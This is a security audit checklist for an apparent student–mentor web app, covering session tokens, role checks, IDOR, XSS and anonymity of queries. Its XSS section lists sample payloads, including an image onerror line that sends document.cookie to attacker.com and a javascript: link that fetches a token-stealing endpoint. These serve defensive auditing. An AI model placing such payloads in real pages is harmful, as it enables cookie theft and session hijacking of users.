# Security Sentinel Audit Rules & Checklist

## 1. Authentication & Session Security
- Authentication tokens (JWTs) must be transmitted via `HttpOnly`, `Secure`, `SameSite=Lax` cookies or cryptographically signed Bearer tokens.
- Expired or tampered sessions must be invalidated immediately.
- Never place unhashed passwords, service role keys, or database credentials into client-side bundles or repository files.

## 2. Role-Based Access Control (RBAC)
- Role verification must be explicit:
  - Check `user.role === 'admin'` before allowing administrative actions.
  - Check `user.role === 'mentor' || user.role === 'admin'` before allowing mentor actions.
  - Do not use loose equality or fallthrough checks.
- Prevent Horizontal Privilege Escalation (IDOR):
  - A student must not be able to edit or withdraw another student's query simply by guessing the `queryId`. Verify `query.student_id === viewer.id` in every mutation handler.

## 3. Content Safety & XSS Attack Surface
- Attack Vectors to verify during audits:
  - Malicious `<a>` tags: `<a href="javascript:fetch('/api/admin/steal-token')">Click here</a>`
  - SVG onload tricks: `<svg onload=alert(1)>`
  - Image onerror attacks: `<img src="invalid" onerror="document.location='https://attacker.com?c='+document.cookie">`
  - CSS injection: `<div style="background:url('javascript:alert(1)')">`
- Remediation:
  - Disallow inline styles and scripts.
  - Enforce Content Security Policy (CSP) headers where possible.
  - Sanitize all rendered HTML using DOMPurify with strict attribute allowlist.

## 4. Anonymity Enforcement
- Review query projection lists in SQL: ensure queries destined for mentors or public lists do not join or select `profiles.email`, `profiles.full_name`, or `profiles.id` when `queries.is_anonymous = true`.
- Mask or randomize avatar images when viewing anonymous tickets.
